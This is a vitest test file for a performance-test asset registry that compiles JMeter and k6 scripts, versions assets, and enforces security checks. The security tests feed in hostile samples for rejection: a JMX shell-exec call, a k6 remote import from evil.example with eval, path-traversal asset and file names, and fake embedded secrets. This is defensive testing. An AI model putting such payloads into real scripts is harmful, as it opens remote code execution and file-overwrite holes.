import { mkdtemp, rm, stat, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import {
  PerformanceAssetExecutor,
  PerformanceAssetRegistry,
  buildP13CorrelationPlan,
  compileP13JMeterJmx,
  compileP13K6Script,
  inspectPerformanceScript,
} from '@ape/integrations';
import { DEFAULT_SECURITY_POLICY, LocalSecretProvider, PolicyEngine } from '@ape/policy';
import {
  CURRENT_SCHEMA_VERSION,
  JourneyIRSchema,
  PolicyViolationError,
  TestDataPlanSchema,
  ValidationError,
  ensureApeWorkspace,
  type CorrelationPlan,
  type JourneyIR,
  type TestDataPlan,
} from '@ape/shared';

function makeValidJourneyAndPlans(): {
  journey: JourneyIR;
  correlationPlan: CorrelationPlan;
  testDataPlan: TestDataPlan;
} {
  const now = new Date().toISOString();
  const journey = JourneyIRSchema.parse({
    schemaVersion: CURRENT_SCHEMA_VERSION,
    id: 'jrn-p14-unit',
    irVersion: '2.0.0',
    applicationId: 'demo-app',
    name: 'Catalog Browse Journey',
    description: 'Simple GET catalog journey for compiler & asset unit tests',
    clusterKey: 'catalog-browse',
    signatureFingerprint: 'fp-catalog-browse-001',
    entryPoint: '/api/catalog',
    baseUrl: 'http://127.0.0.1:8080',
    recordingId: 'rec-unit-001',
    confidence: 0.95,
    createdAt: now,
    updatedAt: now,
    transactions: [
      {
        id: 'tx-catalog',
        name: 'Catalog Browse',
        category: 'browse_catalog',
        stepIds: ['step-01'],
      },
    ],
    steps: [
      {
        id: 'step-01',
        order: 1,
        transactionId: 'tx-catalog',
        name: 'List Catalog',
        method: 'GET',
        path: '/api/catalog',
        normalizedPath: '/api/catalog',
        queryParams: {},
        headers: { accept: 'application/json' },
        expectedStatuses: [200],
        assertions: [{ kind: 'status_in', expected: '200' }],
        thinkTimeMs: 120,
        evidenceIds: ['ev-01'],
      },
    ],
  });

  const correlationPlan = buildP13CorrelationPlan(journey);

  const testDataPlan = TestDataPlanSchema.parse({
    schemaVersion: CURRENT_SCHEMA_VERSION,
    id: 'tdp-p14-unit',
    applicationId: 'demo-app',
    journeyId: 'jrn-p14-unit',
    virtualUsers: 5,
    bindings: [
      {
        id: 'td-01',
        name: 'catalog_items',
        classification: 'business_test_data',
        allocationPolicy: 'shared_read_only',
        columnNames: ['sku', 'qty'],
        csvFilePath: 'data/catalog_items.csv',
        cleanupPolicy: 'recycle',
      },
    ],
    datasetArtifacts: [],
    secretsClean: true,
    availabilityPassed: true,
    collisionRiskDetected: false,
    validationErrors: [],
    generatedAt: now,
  });

  return { journey, correlationPlan, testDataPlan };
}

const VALID_MINIMAL_JMX = `<?xml version="1.0" encoding="UTF-8"?>
<jmeterTestPlan version="1.2" properties="5.0" jmeter="5.6.3">
  <hashTree>
    <TestPlan testname="Unit Plan" enabled="true"/>
    <hashTree>
      <ThreadGroup testname="TG" enabled="true">
        <stringProp name="ThreadGroup.num_threads">\${__P(ape.vu,1)}</stringProp>
      </ThreadGroup>
      <hashTree/>
    </hashTree>
  </hashTree>
</jmeterTestPlan>
`;

const VALID_MINIMAL_K6 = `import http from 'k6/http';
export const options = { vus: Number(__ENV.APE_VUS || 1), iterations: Number(__ENV.APE_ITERATIONS || 1) };
export default function () {
  http.get(__ENV.APE_BASE_URL || 'http://127.0.0.1:8080/api/catalog');
}
`;

describe('P14 Performance Asset Registry, Security & Compiler Parameterization', () => {
  let tmpDir: string;

  beforeEach(async () => {
    tmpDir = await mkdtemp(path.join(os.tmpdir(), 'ape-p14-unit-'));
    await ensureApeWorkspace(tmpDir);
  });

  afterEach(async () => {
    await rm(tmpDir, { recursive: true, force: true });
  });

  it('parameterizes compiled JMeter JMX and k6 scripts for runtime workload overrides', async () => {
    const { journey, correlationPlan, testDataPlan } = makeValidJourneyAndPlans();

    const jmxRes = await compileP13JMeterJmx({
      journey,
      correlationPlan,
      testDataPlan,
      workload: {
        virtualUsers: 3,
        rampUpSeconds: 2,
        loops: 2,
        durationSeconds: 30,
        thinkTimeMs: 100,
      },
    });

    expect(jmxRes.scriptContent).toContain('${__P(ape.vu,3)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.rampUpSeconds,2)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.loops,2)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.scheduler,true)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.durationSeconds,30)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.thinkTimeMs,');
    expect(jmxRes.scriptContent).toContain('${__P(ape.thinkTimeJitterMs,');
    expect(jmxRes.scriptContent).toContain('${__P(ape.base.protocol,http)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.base.host,127.0.0.1)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.base.port,8080)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.auth.username,)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.auth.password,)}');
    expect(jmxRes.scriptContent).toContain('${__P(ape.csv.file,data/catalog_items.csv)}');

    const k6Res = await compileP13K6Script({
      journey,
      correlationPlan,
      testDataPlan,
      workload: { virtualUsers: 3, rampUpSeconds: 2, loops: 2, thinkTimeMs: 100 },
    });

    expect(k6Res.scriptContent).toContain('__ENV.APE_BASE_URL');
    expect(k6Res.scriptContent).toContain('__ENV.APE_AUTH_USERNAME');
    expect(k6Res.scriptContent).toContain('__ENV.APE_AUTH_PASSWORD');
    expect(k6Res.scriptContent).toContain('__ENV.APE_VUS');
    expect(k6Res.scriptContent).toContain('__ENV.APE_ITERATIONS');
    expect(k6Res.scriptContent).toContain('__ENV.APE_DURATION');
    expect(k6Res.scriptContent).toContain('__ENV.APE_RAMP_UP');
    expect(k6Res.scriptContent).toContain('__ENV.APE_STAGES');
    expect(k6Res.scriptContent).toContain('__ENV.APE_THINK_TIME_MS');
  });

  it('stores versioned assets, prevents overwriting released versions, switches active version, and deprecates', async () => {
    const registry = new PerformanceAssetRegistry(tmpDir);

    const v1 = await registry.registerAsset({
      assetId: 'checkout-flow',
      applicationId: 'shop-app',
      name: 'Checkout Flow',
      description: 'Version 1.0.0 of checkout flow',
      version: '1.0.0',
      status: 'released',
      source: 'compiled',
      trusted: true,
      scripts: [
        { engine: 'jmeter', content: VALID_MINIMAL_JMX },
        { engine: 'k6', content: VALID_MINIMAL_K6 },
      ],
      dataTemplates: [{ fileName: 'users.template.csv', content: 'sku,qty\n' }],
      environments: {
        local: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1'] },
      },
    });

    // Verify canonical directory layout
    const assetRoot = path.join(tmpDir, 'performance-tests', 'shop-app', 'checkout-flow');
    expect((await stat(path.join(assetRoot, 'manifest.json'))).isFile()).toBe(true);
    expect((await stat(path.join(assetRoot, 'README.md'))).isFile()).toBe(true);
    expect((await stat(path.join(assetRoot, 'scripts', 'checkout-flow.jmx'))).isFile()).toBe(true);
    expect((await stat(path.join(assetRoot, 'scripts', 'checkout-flow.k6.js'))).isFile()).toBe(
      true,
    );
    expect((await stat(path.join(assetRoot, 'profiles', 'smoke.json'))).isFile()).toBe(true);
    expect((await stat(path.join(assetRoot, 'profiles', 'load.json'))).isFile()).toBe(true);
    expect((await stat(path.join(assetRoot, 'data', 'users.template.csv'))).isFile()).toBe(true);
    expect((await stat(path.join(assetRoot, 'versions', '1.0.0', 'manifest.json'))).isFile()).toBe(
      true,
    );

    expect(v1.manifest.immutable).toBe(true);

    // Attempt to silently overwrite released 1.0.0 -> MUST fail
    await expect(
      registry.registerAsset({
        assetId: 'checkout-flow',
        applicationId: 'shop-app',
        name: 'Checkout Flow Tampered',
        description: 'Overwrite attempt',
        version: '1.0.0',
        status: 'released',
        source: 'compiled',
        trusted: true,
        scripts: [{ engine: 'jmeter', content: VALID_MINIMAL_JMX }],
        environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
      }),
    ).rejects.toThrow(PolicyViolationError);

    // Register 1.1.0 -> succeeds and becomes active
    await registry.registerAsset({
      assetId: 'checkout-flow',
      applicationId: 'shop-app',
      name: 'Checkout Flow v1.1',
      description: 'Version 1.1.0',
      version: '1.1.0',
      status: 'released',
      source: 'compiled',
      trusted: true,
      scripts: [{ engine: 'jmeter', content: VALID_MINIMAL_JMX }],
      environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
    });

    const versions = await registry.listVersions('checkout-flow');
    expect(versions).toEqual(['1.0.0', '1.1.0']);

    // Switch active version back to 1.0.0
    const switched = await registry.selectActiveVersion('checkout-flow', '1.0.0');
    expect(switched.manifest.version).toBe('1.0.0');
    const fetchedActive = await registry.getAsset('checkout-flow');
    expect(fetchedActive.manifest.version).toBe('1.0.0');

    // Deprecate asset
    const dep = await registry.deprecateAsset('checkout-flow', 'Replaced by v2');
    expect(dep.status).toBe('deprecated');
    expect(dep.deprecationReason).toBe('Replaced by v2');
  });

  it('automatically recovers .ape/registry/assets-index.json when missing or corrupted', async () => {
    const registry = new PerformanceAssetRegistry(tmpDir);
    await registry.registerAsset({
      assetId: 'recovery-asset',
      applicationId: 'core-app',
      name: 'Recovery Asset',
      description: 'Tests index rebuild',
      version: '1.0.0',
      status: 'released',
      source: 'compiled',
      trusted: true,
      scripts: [{ engine: 'jmeter', content: VALID_MINIMAL_JMX }],
      environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
    });

    // Corrupt index file
    await writeFile(registry.getIndexFilePath(), '{not-valid-json!!!', 'utf8');
    const recoveredList = await registry.listAssets();
    expect(recoveredList).toHaveLength(1);
    expect(recoveredList[0]?.assetId).toBe('recovery-asset');
    expect(recoveredList[0]?.activeVersion).toBe('1.0.0');

    // Delete index file completely
    await rm(registry.getIndexFilePath(), { force: true });
    const recoveredAgain = await registry.searchAssets('recovery');
    expect(recoveredAgain).toHaveLength(1);
    expect(recoveredAgain[0]?.assetId).toBe('recovery-asset');
  });

  it('blocks embedded raw secrets in scripts, CSV templates, and metadata, and blocks path traversal', async () => {
    const registry = new PerformanceAssetRegistry(tmpDir);

    // Raw secret in JMX
    await expect(
      registry.registerAsset({
        assetId: 'leaky-jmx',
        applicationId: 'sec-app',
        name: 'Leaky',
        description: 'Contains raw password',
        version: '1.0.0',
        source: 'compiled',
        scripts: [
          {
            engine: 'jmeter',
            content: `${VALID_MINIMAL_JMX}<!-- password="SuperSecretPassword123!" -->`,
          },
        ],
        environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
      }),
    ).rejects.toThrow(ValidationError);

    // Raw secret in CSV template
    await expect(
      registry.registerAsset({
        assetId: 'leaky-csv',
        applicationId: 'sec-app',
        name: 'Leaky CSV',
        description: 'Contains raw API key in CSV',
        version: '1.0.0',
        source: 'compiled',
        scripts: [{ engine: 'k6', content: VALID_MINIMAL_K6 }],
        dataTemplates: [
          { fileName: 'creds.template.csv', content: 'api_key=sk_live_verysecretvalue999999\n' },
        ],
        environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
      }),
    ).rejects.toThrow(ValidationError);

    // Path traversal in assetId
    await expect(
      registry.registerAsset({
        assetId: '../evil-asset',
        applicationId: 'sec-app',
        name: 'Evil',
        description: 'Path traversal attempt',
        version: '1.0.0',
        source: 'compiled',
        scripts: [{ engine: 'k6', content: VALID_MINIMAL_K6 }],
        environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
      }),
    ).rejects.toThrow();

    // Path traversal in script fileName
    await expect(
      registry.registerAsset({
        assetId: 'traversal-file',
        applicationId: 'sec-app',
        name: 'Traversal File',
        description: 'Path traversal in filename',
        version: '1.0.0',
        source: 'compiled',
        scripts: [{ engine: 'k6', fileName: '../../pwn.k6.js', content: VALID_MINIMAL_K6 }],
        environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
      }),
    ).rejects.toThrow(ValidationError);
  });

  it('blocks untrusted imported scripts until explicitly inspected and detects dangerous script patterns', async () => {
    const dangerousJmx = inspectPerformanceScript(
      'jmeter',
      `<jmeterTestPlan><SystemSampler/><stringProp>Runtime.getRuntime().exec("whoami")</stringProp></jmeterTestPlan>`,
    );
    expect(dangerousJmx.passed).toBe(false);
    expect(dangerousJmx.issues.some((i) => i.code === 'JMX_OS_PROCESS_SAMPLER')).toBe(true);
    expect(dangerousJmx.issues.some((i) => i.code === 'JMX_SHELL_EXEC')).toBe(true);

    const dangerousK6 = inspectPerformanceScript(
      'k6',
      `import x from 'https://evil.example/mod.js'; eval('1+1');`,
    );
    expect(dangerousK6.passed).toBe(false);
    expect(dangerousK6.issues.some((i) => i.code === 'K6_UNTRUSTED_REMOTE_IMPORT')).toBe(true);
    expect(dangerousK6.issues.some((i) => i.code === 'K6_DYNAMIC_EVAL')).toBe(true);

    const registry = new PerformanceAssetRegistry(tmpDir);
    const imported = await registry.registerAsset({
      assetId: 'imported-untrusted',
      applicationId: 'ext-app',
      name: 'Imported Asset',
      description: 'Untrusted external import',
      version: '1.0.0',
      source: 'imported',
      scripts: [{ engine: 'k6', content: VALID_MINIMAL_K6 }],
      environments: { local: { baseUrl: 'http://127.0.0.1:8080' } },
    });

    expect(imported.manifest.provenance.trusted).toBe(false);
    expect(imported.manifest.validation.scriptInspectionPassed).toBe(false);

    const integrity = await registry.validateAssetIntegrity('imported-untrusted');
    expect(integrity.valid).toBe(false);
    expect(integrity.errors.some((e) => e.includes('Untrusted imported asset'))).toBe(true);

    const policy = new PolicyEngine({
      ...DEFAULT_SECURITY_POLICY,
      allowedDomains: ['127.0.0.1', 'localhost'],
    });
    const secretProvider = new LocalSecretProvider(tmpDir);
    const executor = new PerformanceAssetExecutor({
      workspaceRoot: tmpDir,
      policyEngine: policy,
      secretProvider,
      assetRegistry: registry,
    });

    await expect(
      executor.executeAsset({ assetId: 'imported-untrusted', profile: 'smoke' }),
    ).rejects.toThrow(PolicyViolationError);
  });
});
